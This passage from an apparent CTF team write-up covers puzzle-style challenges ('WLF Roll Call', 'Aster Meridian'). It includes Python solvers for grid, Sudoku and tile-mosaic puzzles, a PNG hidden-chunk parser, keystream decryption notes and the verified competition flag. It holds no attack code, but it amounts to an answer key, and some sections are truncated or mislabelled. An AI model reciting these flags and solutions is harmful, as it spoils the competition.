Sequence 02: DECRYPTED | 2 records
Sequence 03: DECRYPTED | 2 records
Sequence 04: DECRYPTED | 2 records
Sequence 05: DECRYPTED | 2 records
Sequence 06: DECRYPTED | 2 records
Sequence 07: DECRYPTED | 2 records
Sequence 08: DECRYPTED | 2 records
Sequence 09: DECRYPTED | 2 records
Sequence 10: DECRYPTED | 2 records
Sequence 11: DECRYPTED | 2 records
Sequence 12: DECRYPTED | 2 records
Sequence 13: DECRYPTED | 2 records
Sequence 14: DECRYPTED | 2 records
Sequence 15: DECRYPTED | 2 records
Sequence 16: DECRYPTED | 2 records
Sequence 17: DECRYPTED | 2 records
Sequence 18: DECRYPTED | 2 records

=== VERIFICATION SUMMARY ===
Puzzle sequences decrypted: 18/18
Computational records: 36
Terminal sequence: VERIFIED
Total sequences decrypted: 19/19

=== FINAL FLAG ===
BYPASS_CTF{3v3ry_m1551n9_f4c3_m4773r3d}
```

- Screenshot: Sudoku Dispatch Recovery (`./evidence/wlf-roll-call/03-sudoku-dispatch-recovery.png`)

### Step 4: Technical Analysis
1. **Stage 1 Key Schedule:** - `key = SHA256(json.dumps(prev_result, separators=(',', ':'), ensure_ascii=True).encode('utf-8'))` - `stream = BLAKE2b(nonce || u32be(0), key=key, digest_size=32) || BLAKE2b(nonce || u32be(1), key=key, digest_size=32) || ...` -...

*Script (`test_ivory.py`):*
```python
import json
import sys
import time
sys.path.insert(0, '/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/wlf_roll_call')
import stage2_solve as s

def expand_run_options(runs, total, n):
    null_idxs = [i for i, v in enumerate(runs) if v is None]
    if not null_idxs:
        return [tuple(runs)]
    known_sum = sum(v for v in runs if v is not None)
    missing = total - known_sum
    k = len(runs)
    # Check min space required: total + k - 1 <= n
    if total + k - 1 > n or missing < len(null_idxs):
        return []
    if len(null_idxs) == 1:
        r = list(runs)
        r[null_idxs[0]] = missing
        return [tuple(r)]
    if len(null_idxs) == 2:
        i0, i1 = null_idxs
        opts = []
        for x in range(1, missing):
            y = missing - x
            r = list(runs)
            r[i0] = x
            r[i1] = y
            opts.append(tuple(r))
        return opts
    raise NotImplementedError(f"{len(null_idxs)} nulls")

def propagate_line_dp(runs, n, k1, k0):
    """Return (possible, can1_mask, can0_mask) for a single concrete run tuple."""
    k = len(runs)
    # pref[i] = bitmask of positions p in [0..n] where runs[0..i-1] can end (with a gap after unless p==n and i==k)
    # Better: use pref[i][p] meaning runs[0..i-1] are placed completely within cells [0..p-1],
    # and if i < k, cell p is NOT forced inside run i-1 (so gap already handled).
    # Actually simplest exact formulation:
    # start_ok[i][s] = run i can start at s (0..n-run_i) AND runs 0..i-1 fit in 0..s-2 AND no known_1 in gap.
    pref = [0] * (k + 1)
    # pref[0] bit p: no known_1 in [0..p-1]
    m = 1  # bit 0 always valid
    ok = True
    for p in range(n):
        if ok and not ((k1 >> p) & 1):
            m |= (1 << (p + 1))
        else:
            ok = False
    pref[0] = m

    # Actually let's use simple boolean arrays of length n+2; n=24 is tiny!
    # fwd[i][p]: runs 0..i-1 placed strictly inside [0..p-1]
    # Transition:
    #   cell p is 0 (not in k1): fwd[i][p+1] |= fwd[i][p]
    #   run i placed at [p, p+L) (no k0 in [p, p+L)):
    #     if i+1 < k and p+L < n and cell p+L not in k1: fwd[i+1][p+L+1] |= fwd[i][p]
    #     if i+1 == k: fwd[i+1][p+L] |= fwd[i][p]
    fwd = [[False] * (n + 1) for _ in range(k + 1)]
    fwd[0][0] = True
    for i in range(k + 1):
        fi = fwd[i]
        for p in range(n):
            if not fi[p]:
                continue
            if not ((k1 >> p) & 1):
                fi[p + 1] = True
            if i < k:
                L = runs[i]
                end = p + L
                if end <= n:
                    rmask = ((1 << L) - 1) << p
                    if (k0 & rmask) == 0:
                        if i + 1 < k:
                            if end < n and not ((k1 >> end) & 1):
                                fwd[i + 1][end + 1] = True
                        else:
                            fwd[i + 1][end] = True
    if not fwd[k][n]:
        return False, 0, 0

    # Backward DP: bwd[i][p]: runs i..k-1 placed strictly inside [p..n-1]
    bwd = [[False] * (n + 1) for _ in range(k + 1)]
    bwd[k][n] = True
    for i in range(k, -1, -1):
        bi = bwd[i]
        for p in range(n, 0, -1):
            if not bi[p]:
                continue
            if not ((k1 >> (p - 1)) & 1):
                bi[p - 1] = True
        if i > 0:
            L = runs[i - 1]
            bi_prev = bwd[i - 1]
            for p in range(n - L, -1, -1):
                rmask = ((1 << L) - 1) << p
                if (k0 & rmask) != 0:
                    continue
                if i < k:
                    end = p + L
                    if end < n and not ((k1 >> end) & 1) and bi[end + 1]:
                        bi_prev[p] = True
                else:
                    if bi[p + L]:
                        bi_prev[p] = True

    can0 = 0
    can1 = 0
    # Cell p can be 0 iff there is some i in 0..k with fwd[i][p] and bwd[i][p+1]
    for p in range(n):
        if not ((k1 >> p) & 1):
            for i in range(k + 1):
                if fwd[i][p] and bwd[i][p + 1]:
                    can0 |= (1 << p)
                    break
    # Run i can occupy [p, p+L) iff fwd[i][p] and (no k0 in [p,p+L)) and gap/end matches bwd[i+1]
    for i in range(k):
        L = runs[i]
        fi = fwd[i]
        bi1 = bwd[i + 1]
        for p in range(n - L + 1):
            if not fi[p]:
                continue
            rmask = ((1 << L) - 1) << p
            if (k0 & rmask) != 0:
                continue
            if i + 1 < k:
                end = p + L
                if end < n and not ((k1 >> end) & 1) and bi1[end + 1]:
                    can1 |= rmask
                    can0 |= (1 << end)
            else:
                if bi1[p + L]:
                    can1 |= rmask
    return True, can1, can0

def solve_ivory(data):
    n = data['size']
    row_opts = [expand_run_options(r['runs'], r['total'], n) for r in data['rows']]
    col_opts = [expand_run_options(c['runs'], c['total'], n) for c in data['columns']]
    row_tot = [r['total'] for r in data['rows']]
    col_tot = [c['total'] for c in data['columns']]
    quads = data['quadrants']
    diag_main, diag_anti = data['diagonals']
    half = n // 2

    # Grid stored as row bitmasks (r_k1, r_k0) and col bitmasks (c_k1, c_k0)
    def set_cell(rk1, rk0, ck1, ck0, r, c, val):
        if val == 1:
            if (rk0[r] >> c) & 1:
                return False
            rk1[r] |= (1 << c)
            ck1[c] |= (1 << r)
        else:
            if (rk1[r] >> c) & 1:
                return False
            rk0[r] |= (1 << c)
            ck0[c] |= (1 << r)
        return True

    def check_global_counts(rk1, rk0, ck1, ck0):
        changed = False
        # Quadrants: TL, TR, BL, BR
        q_ranges = [
            (0, half, 0, half, quads[0]),
            (0, half, half, n, quads[1]),
            (half, n, 0, half, quads[2]),
            (half, n, half, n, quads[3]),
        ]
        for r0, r1, c0, c1, target in q_ranges:
            cmask = ((1 << (c1 - c0)) - 1) << c0
            ones = 0
            unk = []
            for r in range(r0, r1):
                o = rk1[r] & cmask
                z = rk0[r] & cmask
                ones += o.bit_count()
                u = cmask & ~(o | z)
                while u:
                    lsb = u & -u
                    unk.append((r, lsb.bit_length() - 1))
                    u ^= lsb
            rem = target - ones
            if rem < 0 or rem > len(unk):
                return False, False
            if unk:
                if rem == 0:
                    for r, c in unk:
                        set_cell(rk1, rk0, ck1, ck0, r, c, 0)
                    changed = True
                elif rem == len(unk):
                    for r, c in unk:
                        set_cell(rk1, rk0, ck1, ck0, r, c, 1)
                    changed = True
        # Main diag
        ones = 0
        unk = []
        for i in range(n):
            if (rk1[i] >> i) & 1:
                ones += 1
            elif not ((rk0[i] >> i) & 1):
                unk.append((i, i))
        rem = diag_main - ones
        if rem < 0 or rem > len(unk):
            return False, False
        if unk:
            if rem == 0:
                for r, c in unk:
                    set_cell(rk1, rk0, ck1, ck0, r, c, 0)
                changed = True
            elif rem == len(unk):
                for r, c in unk:
                    set_cell(rk1, rk0, ck1, ck0, r, c, 1)
                changed = True
        # Anti diag
        ones = 0
        unk = []
        for i in range(n):
            j = n - 1 - i
            if (rk1[i] >> j) & 1:
                ones += 1
            elif not ((rk0[i] >> j) & 1):
                unk.append((i, j))
        rem = diag_anti - ones
        if rem < 0 or rem > len(unk):
            return False, False
        if unk:
            if rem == 0:
                for r, c in unk:
                    set_cell(rk1, rk0, ck1, ck0, r, c, 0)
                changed = True
            elif rem == len(unk):
                for r, c in unk:
                    set_cell(rk1, rk0, ck1, ck0, r, c, 1)
                changed = True
        return True, changed

    def propagate(rk1, rk0, ck1, ck0, ropts, copts):
        changed = True
        full = (1 << n) - 1
        while changed:
            changed = False
            for r in range(n):
                k1, k0 = rk1[r], rk0[r]
                if k1 & k0:
                    return False
                new_opts = []
                u1 = 0
                u0 = 0
                for opt in ropts[r]:
                    ok, c1, c0 = propagate_line_dp(opt, n, k1, k0)
                    if ok:
                        new_opts.append(opt)
                        u1 |= c1
                        u0 |= c0
                if not new_opts:
                    return False
                ropts[r] = new_opts
                f1 = u1 & ~u0 & ~k1
                f0 = u0 & ~u1 & ~k0
                if f1 | f0:
                    changed = True
                    m = f1
                    while m:
                        lsb = m & -m
                        c = lsb.bit_length() - 1
                        if not set_cell(rk1, rk0, ck1, ck0, r, c, 1):
                            return False
                        m ^= lsb
                    m = f0
                    while m:
                        lsb = m & -m
                        c = lsb.bit_length() - 1
                        if not set_cell(rk1, rk0, ck1, ck0, r, c, 0):
                            return False
                        m ^= lsb
            for c in range(n):
                k1, k0 = ck1[c], ck0[c]
                if k1 & k0:
                    return False
                new_opts = []
                u1 = 0
                u0 = 0
                for opt in copts[c]:
                    ok, c1, c0 = propagate_line_dp(opt, n, k1, k0)
                    if ok:
                        new_opts.append(opt)
                        u1 |= c1
                        u0 |= c0
                if not new_opts:
                    return False
                copts[c] = new_opts
                f1 = u1 & ~u0 & ~k1
                f0 = u0 & ~u1 & ~k0
                if f1 | f0:
                    changed = True
                    m = f1
                    while m:
                        lsb = m & -m
                        r = lsb.bit_length() - 1
                        if not set_cell(rk1, rk0, ck1, ck0, r, c, 1):
                            return False
                        m ^= lsb
                    m = f0
                    while m:
                        lsb = m & -m
                        r = lsb.bit_length() - 1
                        if not set_cell(rk1, rk0, ck1, ck0, r, c, 0):
                            return False
                        m ^= lsb
            ok, ch2 = check_global_counts(rk1, rk0, ck1, ck0)
            if not ok:
                return False
            if ch2:
                changed = True
        return True

    sols = set()

    def bt(rk1, rk0, ck1, ck0, ropts, copts):
        rk1, rk0, ck1, ck0 = rk1[:], rk0[:], ck1[:], ck0[:]
        ropts = [x[:] for x in ropts]
        copts = [x[:] for x in copts]
        if not propagate(rk1, rk0, ck1, ck0, ropts, copts):
            return
        full = (1 << n) - 1
        # Check if solved
        unk = None
        for r in range(n):
            u = full & ~(rk1[r] | rk0[r])
            if u:
                c = (u & -u).bit_length() - 1
                unk = (r, c)
                break
        if unk is None:
            sols.add(''.join(str((rk1[r] >> c) & 1) for r in range(n) for c in range(n)))
            return
        # Branch on an unknown cell inside a row/col with fewest unknowns
        best_pos = unk
        best_cnt = 100
        for r in range(n):
            u = full & ~(rk1[r] | rk0[r])
            if u and u.bit_count() < best_cnt:
                best_cnt = u.bit_count()
                best_pos = (r, (u & -u).bit_length() - 1)
        for c in range(n):
            u = full & ~(ck1[c] | ck0[c])
            if u and u.bit_count() < best_cnt:
                best_cnt = u.bit_count()
                best_pos = ((u & -u).bit_length() - 1, c)
        r, c = best_pos
        for val in (1, 0):
            nrk1, nrk0, nck1, nck0 = rk1[:], rk0[:], ck1[:], ck0[:]
            set_cell(nrk1, nrk0, nck1, nck0, r, c, val)
            bt(nrk1, nrk0, nck1, nck0, ropts, copts)

    t0 = time.time()
    bt([0] * n, [0] * n, [0] * n, [0] * n, row_opts, col_opts)
    print(f"Solved in {time.time() - t0:.2f}s, {len(sols)} sols")
    assert len(sols) == 1
    return next(iter(sols))

if __name__ == '__main__':
    cache = json.load(open('/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/wlf_roll_call/stage2_cache.json'))
    ar = s.load_archives()
    txt = s.decrypt_stage('WC', 8, cache['7']['joined'], ar[8])
    recs = s.parse_records(txt)
    ans = solve_ivory(recs[0]['observations'][0]['json'])
    print("ANS len:", len(ans), "preview:", ans[:48])
```

*Output (sudoku-output.txt):*
```text
=== SUDOKU DISPATCH RECOVERY ===
Algorithm: bitmask MRV backtracking
Unique solution:

1 7 2 8 5 3 6 4 9
3 5 8 6 9 4 2 1 7
4 9 6 2 7 1 8 3 5
5 2 1 3 8 9 4 7 6
9 8 3 4 6 7 1 5 2
7 6 4 1 2 5 3 9 8
2 4 7 5 1 8 9 6 3
8 1 5 9 3 6 7 2 4
6 3 9 7 4 2 5 8 1

Sudoku constraints: VERIFIED
Glyph lookups: 57
Dispatch: DISPATCH-401A2A1E84018525306FDEF2CA79570BDF68DC09BB695500

=== FIRST INNER SEQUENCE ===
SHAKE256 + zlib: SUCCESS
Record: State Bus
Record: Scarred Inscription
```

- Screenshot: Shake256 Final Flag (`./evidence/wlf-roll-call/04-shake256-final-flag.png`)

### Step 5: Solution Walkthrough
Step 1 — Solve Stage 1 (`C01`–`C35`) and Recover Archive Token All 35 sealed records were exported to `sealed_data.py` and solved sequentially using `solve.py` / `solve_all.py`, caching verified canonical results in `solved.json`: *Notable fix during Stage...

### Step 6: Solution Script / Proof of Concept
Core Stage 1 decryption helper (`solve.py` / `solve_all.py`): Core Stage 2 decryption helper (`stage2_init.py` / `stage2_solve.py`): All complete solver scripts and verified intermediate caches are preserved in the workspace (originally created in...

## Verified Flag
```text
BYPASS_CTF{3v3ry_m1551n9_f4c3_m4773r3d}
```

## Takeaway
Deterministic verification across all Miscellaneous stages recovered WLF Roll Call.

---

## OSINT

### Aster Meridian

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, RANSAC

## Challenge Description
> A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final journey.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Aster%20Meridian)

## Triage & Core Vulnerability Summary
*Aster Meridian* is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dispatch string (`DISPATCH-...`) recovered by aligning six rotated/reflected sub-plates onto a 96×96 character grid using a faulty pairwise squared-distance matrix. That dispatch string unlocks the first of 61 ancillary PNG `aSTr` chunks, each XOR-encrypted with a `SHAKE256` keystream derived from the previous stage's canonical answer(s) and compressed with `zlib`.

1. **Image geometry & palette:** - Image dimensions: `1910 × 1280`, mode `RGB`, background color `(237, 230, 206)`. - Main atlas grid occupies `x ∈ [35, 995)`, `y ∈ [90, 1050)`: exactly `96 × 96` cells of `10 × 10` pixels each. - Each atlas cell uses one of **7** exact background colors and foreground glyph color `(22, 35, 40)` with no anti-aliasing: - `(189, 199, 220)` (1,517 cells) - `(218, 201, 160)` (1,351 cells) - `(180, 202, 172)` (1,318 cells) - `(158, 190, 200)` (1,310 cells) - `(218, 175, 155)` (1,273 cells) - `(155, 188, 167)` (1,243 cells) - `(171, 165, 190)` (1,204 cells) -...

**Core Mechanism:** 1. **Stage 0 (Visual Atlas + Distance Graph):** - Searching all 8 dihedral symmetries (4 rotations × 2 reflections) of each 11×11 plate color matrix against the 96×96 atlas yields **no exact 121/121 match**, because 3 cells per plate are intentionally altered. - Fuzzy matching produces **exactly 3 candidate placements per plate**, every one scoring **118/121** and aligned to `(2 + 14i, 2 + 14j)` for `i, j ∈ {0..5}`: - `A`: `(44,72), (16,16), (16,2)` (`flip=0, rot=90`) - `B`: `(58,44), (2,58), (2,2)` (`flip=0, rot=90`) - `C`: `(72,44), (30,44), (2,16)` (`flip=0, rot=0`) - `D`: `(72,2),...

## Chronological Investigation & Execution
### Step 1: B. Category-wise Technical Writeups
Misc / Forensic-Algorithmic (Official Category Label Unavailable)

*Script (`inspect_artifact.py`):*
```python
import struct
import hashlib
import zlib
import json
from pathlib import Path
from collections import Counter
from PIL import Image

p = Path("Aster_Meridian.png")
raw = p.read_bytes()

assert raw[:8] == b"\x89PNG\r\n\x1a\n"

im = Image.open(p)

print("=== ASTER MERIDIAN ===")
print("File:",p.name)
print("Size:",len(raw),"bytes")
print("SHA256:",hashlib.sha256(raw).hexdigest())
print("Dimensions:",im.width,"x",im.height)
print("Color mode:",im.mode)

counts = Counter()
metadata = {}
archives = {}
i = 8

while i < len(raw):
    n = struct.unpack(">I",raw[i:i+4])[0]
    kind = raw[i+4:i+8]
    payload = raw[i+8:i+8+n]
    crc = struct.unpack(">I",raw[i+8+n:i+12+n])[0]

    assert zlib.crc32(kind+payload)&0xffffffff == crc

    counts[kind.decode("ascii")] += 1

    if kind == b"tEXt":
        k,v = payload.split(b"\x00",1)
        metadata[k.decode()] = v.decode()

    if kind == b"aSTr":
        seq = struct.unpack(">I",payload[:4])[0]
        assert seq not in archives
        archives[seq] = payload[4:]

    i += n+12

    if kind == b"IEND":
        break

assert sorted(archives)==list(range(1,62))

print("\n=== PNG CHUNK DISTRIBUTION ===")

for k,v in counts.items():
    print(f"{k:8s}: {v}")

print("Chunk CRC32 validation: PASSED")

print("\n=== HIDDEN ARCHIVE ===")
print("Encrypted chunks:",len(archives))
print("Sequence range:",min(archives),"-",max(archives))
print("Ciphertext bytes:",sum(map(len,archives.values())))

print("\n=== ARCHIVE METADATA ===")

meta = json.loads(metadata["archive-record"])

for k in ("edition","count","domain","initial","terminal"):
    print(f"{k}: {meta[k]}")

print("Encryption: SHAKE256 XOR")
print("Compression: zlib")
```

- Screenshot: Png Hidden Archive Inspection (`./evidence/aster-meridian/01-png-hidden-archive-inspection.png`)

### Step 2: Challenge Overview
*Aster Meridian* is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dispatch string (`DISPATCH-...`) recovered by aligning six rotated/reflected sub-plates onto a 96×96 character...

*Script (`solve_all.py`):*
```python
import sys, json
sys.path.insert(0, "scratch")
import am_lib, solvers_a, solvers_b, solvers_c, solvers_d, solvers_e, solvers_f, solvers_g, solvers_h, solvers_i, solvers_j, solvers_k, solvers_l, solvers_m, solvers_n, solvers_o, solvers_p, solvers_q, solvers_r, solvers_s, solvers_t, solvers_u, solvers_v, solvers_w, solvers_x, solvers_y, solvers_z, solvers_aa, solvers_ab, solvers_ac, solvers_ad, solvers_ae, solvers_af, solvers_ag, solvers_ah, solvers_ai

def solve_article(title, desc, js):
    if title == "Mosaic of Salt: Damaged Tesserae":
        return solvers_a.solve_mosaic(js)
    if title == "Polyform Foundry":
        return solvers_a.solve_polyform(js[0]["json"])
    if title == "Rotated Bit Bus":
        return solvers_b.solve_rotated_bit_bus(js[0]["json"])
    if title == "Drift Register":
        return solvers_b.solve_drift_register(js[0]["json"])
    if title == "Overlapping Export":
        return solvers_c.solve_overlapping_export(js[0]["json"], desc)
    if title == "Fragmented Seating":
        return solvers_c.solve_fragmented_seating(js[0]["json"])
    if title == "Sable Grammar: Fractured Dialects":
        return solvers_d.solve_sable_grammar(js[0]["json"])
    if title == "Drifted Public Clocks":
        return solvers_d.solve_drifted_clocks(js[0]["json"])
    if title == "Interaction Ghost":
        return solvers_e.solve_interaction_ghost(js[0]["json"])
    if title == "Calibration Film":
        return solvers_e.solve_calibration_film(js, desc)
    if title == "Single-Pass Itinerary":
        return solvers_f.solve_itinerary(js[0]["json"])
    if title == "Circular Bloom: Repeated Islands":
        return solvers_f.solve_circular_bloom(js)
    if title == "Factory Interlock":
        return solvers_g.solve_factory_interlock(js[0]["json"])
    if title == "Congruence Matrix":
        return solvers_g.solve_congruence_matrix(js[0]["json"])
    if title == "Network Projection":
        return solvers_h.solve_network_projection(js[0]["json"])
    if title == "Signed Road Register":
        return solvers_h.solve_signed_road(js[0]["json"])
    if title == "Matching Vault":
        return solvers_i.solve_matching_vault(js)
    if title == "Column Cipher":
        return solvers_i.solve_column_cipher(js[0]["json"])
    if title == "Sequence Alignment":
        return solvers_j.solve_sequence_alignment(js[0]["json"])
    if title == "Adjacent Powers":
        return solvers_j.solve_adjacent_powers(js[0]["json"])
    if title == "Coupled Placement":
        return solvers_k.solve_coupled_placement(js[0]["json"])
    if title == "Projective Alphabet":
        return solvers_k.solve_projective_alphabet(js[0]["json"])
    if title == "Stripe Morgue":
        return solvers_l.solve_stripe_morgue(js)
    if title == "Serpentine Film":
        return solvers_l.solve_serpentine_film(js[0]["json"])
    if title == "Last Logbook: Anonymous Media":
        return solvers_m.solve_last_logbook(js)
    if title == "Unwritten Parities":
        return solvers_m.solve_unwritten_parities(js[0]["json"])
    if title == "Threefold Budget":
        return solvers_n.solve_threefold_budget(js[0]["json"])
    if title == "Split Codeword":
        return solvers_n.solve_split_codeword(js[0]["json"])
    if title == "Subset Transcript":
        return solvers_o.solve_subset_transcript(js[0]["json"])
    if title == "Scarred Inscription":
        return solvers_o.solve_scarred_inscription(js[0]["json"])
    if title == "Prism Matrix":
        return solvers_p.solve_prism_matrix(js)
    if title == "Sealed Cargo":
        return solvers_p.solve_sealed_cargo(js[0]["json"])
    if title == "Circular Multiplication":
        return solvers_q.solve_circular_mult(js[0]["json"])
    if title == "Archive of Echoes: Broken Directory":
        return solvers_q.solve_archive_echoes(js)
    if title == "Copper Ledger: Split Settlement":
        return solvers_r.solve_copper_ledger(js)
    if title == "Trajectory Forge":
        return solvers_r.solve_trajectory_forge(js[0]["json"])
    if title == "Numbered Shares":
        return solvers_s.solve_numbered_shares(js[0]["json"])
    if title == "Relative Datum":
        return solvers_s.solve_relative_datum(js)
    if title == "Residue Mirror":
        return solvers_t.solve_residue_mirror(js[0]["json"])
    if title == "Erased Stripes":
        return solvers_t.solve_erased_stripes(js, desc)
    if title == "Projection Calc":
        return solvers_u.solve_projection_calc(js[0]["json"])
    if title == "Weighted Syntax":
        return solvers_u.solve_weighted_syntax(js[0]["json"])
    if title == "Differential Stream":
        return solvers_v.solve_differential_stream(js, desc)
    if title == "Transposed Bitplanes":
        return solvers_v.solve_transposed_bitplanes(js, desc)
    if title == "Meridian Ash: Broken Datum":
        return solvers_w.solve_meridian_ash(js)
    if title == "Latent Channel":
        return solvers_w.solve_latent_channel(js[0]["json"])
    if title == "Mutual Preference":
        return solvers_x.solve_mutual_preference(js[0]["json"])
    if title == "Perspective Survey":
        return solvers_x.solve_perspective_survey(js[0]["json"])
    if title == "Phase Mesh":
        return solvers_y.solve_phase_mesh(js[0]["json"])
    if title == "Root Register":
        return solvers_y.solve_root_register(js[0]["json"])
    if title == "Twofold Inventory":
        return solvers_z.solve_twofold_inventory(js[0]["json"])
    if title == "Cipher Cages":
        return solvers_z.solve_cipher_cages(js[0]["json"])
    if title == "Cold Constellation: Twin Plates":
        return solvers_aa.solve_cold_constellation(js)
    if title == "Anonymous Scans":
        return solvers_aa.solve_anonymous_scans(js[0]["json"])
    if title == "Lane Permutation":
        return solvers_ab.solve_lane_permutation(js, desc)
    if title == "Mixed Radix":
        return solvers_ab.solve_mixed_radix(js[0]["json"])
    if title == "Reordered Alphabet":
        return solvers_ac.solve_reordered_alphabet(js, desc)
    if title == "Reservoir Relay":
        return solvers_ac.solve_reservoir_relay(js[0]["json"])
    if title == "Ghost Instrument: Coupled Sensors":
        return solvers_ad.solve_ghost_instrument(js)
    if title == "Affine Transport":
        return solvers_ad.solve_affine_transport(js, desc)
    if title == "Hidden Dendrite":
        return solvers_ae.solve_hidden_dendrite(js[0]["json"])
    if title == "Balanced Severance":
        return solvers_ae.solve_balanced_severance(js[0]["json"])
    if title == "Blackout Timetable":
        return solvers_af.solve_blackout_timetable(js)
    if title == "Violet Transit: Curfew Network":
        return solvers_af.solve_violet_transit(js[0]["json"])
    if title == "Red Dispatch: Shared Rig":
        return solvers_ag.solve_red_dispatch(js[0]["json"])
    if title == "Composite Register":
        return solvers_ag.solve_composite_register(js[0]["json"])
    if title == "Ivory Mosaic: Missing Runs":
        return solvers_ah.solve_ivory_mosaic(js[0]["json"])
    if title == "Causal Order":
        return solvers_ah.solve_causal_order(js[0]["json"])
    if title == "Unglossed Register":
        return solvers_ai.solve_unglossed_register(js)
    if title == "Fracture Plane":
        return solvers_ai.solve_fracture_plane(js[0]["json"])
    return None

def run():
    st = am_lib.load_state()
    start = max(int(k) for k in st["answers"]) + 1
    for seq in range(start, 62):
        html = am_lib.get_chunk(seq)
        if seq == 61:
            print("=== TERMINAL CHUNK 61 ===")
            print(html)
            return
        arts = am_lib.parse_articles(html)
        if not arts:
            print(f"Chunk {seq}: no articles found! raw head: {html[:500]}")
            return
        answers = []
        missing = []
        for i, (t, desc, js) in enumerate(arts):
            res = solve_article(t, desc, js)
            if res is None:
                missing.append((i, t, desc, js))
            else:
                answers.append(res)
        if missing:
            print(f"\n[STOP at chunk {seq}] Unknown article(s):")
            for i, t, desc, js in missing:
                print(f"\n=== [{i}] {t} ===")
                print(desc)
                for item in js[:2]:
                    if "json" in item:
                        j = item["json"]
                        if isinstance(j, dict):
                            print(f"  json {item['name']} keys={list(j.keys())}")
                            for k, v in j.items():
                                print(f"    {k}: {str(v)[:200]}")
                        else:
                            print(f"  json {item['name']} list len={len(j)} sample={str(j[:2])[:200]}")
                    else:
                        print(f"  bin {item['name']} b64len={len(item.get('base64',''))}")
            return
        am_lib.record_answer(seq, "\n".join(answers))

if __name__ == "__main__":
    run()
```

*Output (inspection-output.txt):*
```text
=== ASTER MERIDIAN ===
File: Aster_Meridian.png
Size: 754871 bytes
SHA256: f965611b560dd15191cb1bf1053008352745ea7ea8834ec6491ac624b5e03371
Dimensions: 1910 x 1280
Color mode: RGB

=== PNG CHUNK DISTRIBUTION ===
IHDR    : 1
tEXt    : 2
IDAT    : 1
aSTr    : 61
IEND    : 1
Chunk CRC32 validation: PASSED

=== HIDDEN ARCHIVE ===
Encrypted chunks: 61
Sequence range: 1 - 61
Ciphertext bytes: 588643

=== ARCHIVE METADATA ===
edition: 4
count: 61
domain: AM
initial: recovered dispatch
terminal: UTF-8 flag
Encryption: SHAKE256 XOR
Compression: zlib
```

- Screenshot: Fuzzy Plate Matching (`./evidence/aster-meridian/02-fuzzy-plate-matching.png`)

### Step 3: Initial Observations
1. **Image geometry & palette:** - Image dimensions: `1910 × 1280`, mode `RGB`, background color `(237, 230, 206)`. - Main atlas grid occupies `x ∈ [35, 995)`, `y ∈ [90, 1050)`: exactly `96 × 96` cells of `10 × 10` pixels each.

*Script (`solvers_a.py`):*
```python
import base64
import numpy as np

def parse_ppm(b64):
    raw = base64.b64decode(b64)
    # P6\nW H\n255\n<bytes>
    parts = raw.split(b'\n', 3)
    w, h = map(int, parts[1].split())
    arr = np.frombuffer(parts[3], dtype=np.uint8).reshape((h, w, 3))
    return arr

def solve_mosaic(js):
    card = js[0]["json"]
    N = card["size"]
    anchor = card["anchor"]
    thresh = card["threshold"]
    
    tiles = {}
    for item in js[1:]:
        tid = item["name"].split("/")[-1].replace(".ppm", "")
        tiles[tid] = parse_ppm(item["base64"])
    
    tids = sorted(tiles.keys())
    T = len(tids)
    # For each tile and k (clockwise 90-deg turns: np.rot90(img, -k)),
    # compute 4 edges read clockwise around tile (22 non-corner pixels):
    # top: row 0, cols 1..w-2 (left->right)
    # right: col w-1, rows 1..h-2 (top->bottom)
    # bottom: row h-1, cols w-2..1 (right->left)
    # left: col 0, rows h-2..1 (bottom->top)
    edges = np.zeros((T, 4, 4, 22, 3), dtype=np.int16) # tile, k, side(0=T,1=R,2=B,3=L)
    is_dark = np.zeros((T, 4, 4), dtype=bool)
    for ti, tid in enumerate(tids):
        img = tiles[tid]
        for k in range(4):
            r = np.rot90(img, -k)
            e = [
                r[0, 1:-1, :],
                r[1:-1, -1, :],
                r[-1, -2:0:-1, :],
                r[-2:0:-1, 0, :],
            ]
            for s in range(4):
                edges[ti, k, s] = e[s]
                is_dark[ti, k, s] = bool(np.all(e[s] <= 6))
    
    # Precompute valid neighbor transitions:
    # right_match[(ti, k)] -> list of (tj, kj)
    # down_match[(ti, k)] -> list of (tj, kj)
    # For adjoining edges, reverse the second edge sequence
    right_ok = {}
    down_ok = {}
    # Faster with numpy broadcasting!
    # side 1 (right) of u matches side 3 (left) of v
    # side 2 (bottom) of u matches side 0 (top) of v
    E_flat = edges.reshape(T*4, 4, 22*3)
    D_flat = is_dark.reshape(T*4, 4)
    rev_idx = np.arange(21, -1, -1)
    E_rev = edges[:, :, :, rev_idx, :].reshape(T*4, 4, 22*3)
    
    def match_matrix(s1, s2):
        # (T*4, 66) vs (T*4, 66)
        a = E_flat[:, s1, :] # (M, 66)
        b = E_rev[:, s2, :]  # (M, 66)
        # chunk to save memory
        M = len(a)
        adj = [[] for _ in range(M)]
        for i in range(M):
            if D_flat[i, s1]:
                continue
            d = np.abs(b - a[i]).sum(axis=1)
            ok = np.where((d <= thresh) & (~D_flat[:, s2]))[0]
            ti = i // 4
            adj[i] = [(int(j), int(d[j])) for j in ok if j // 4 != ti]
            adj[i].sort(key=lambda x: x[1])
        return adj
    
    rm = match_matrix(1, 3)
    dm = match_matrix(2, 0)
    
    # Build sets for fast intersection
    rm_set = [set(j for j, _ in lst) for lst in rm]
    dm_set = [set(j for j, _ in lst) for lst in dm]
    
    # Valid orientations at cell (r, c)
    anchor_ti = tids.index(anchor)
    # Find valid orientation for anchor at (0,0): top dark, left dark, right not dark, bottom not dark
    board = [[-1]*N for _ in range(N)]
    used = [False]*T
    
    start_cands = []
    for k in range(4):
        idx = anchor_ti*4 + k
        if D_flat[idx, 0] and D_flat[idx, 3] and not D_flat[idx, 1] and not D_flat[idx, 2]:
            start_cands.append(idx)
    
    def cell_dark_ok(idx, r, c):
        if (r == 0) != bool(D_flat[idx, 0]): return False
        if (r == N-1) != bool(D_flat[idx, 2]): return False
        if (c == 0) != bool(D_flat[idx, 3]): return False
        if (c == N-1) != bool(D_flat[idx, 1]): return False
        return True
    
    sol = [None]
    def bt(pos):
        if sol[0] is not None:
            return
        if pos == N*N:
            sol[0] = [row[:] for row in board]
            return
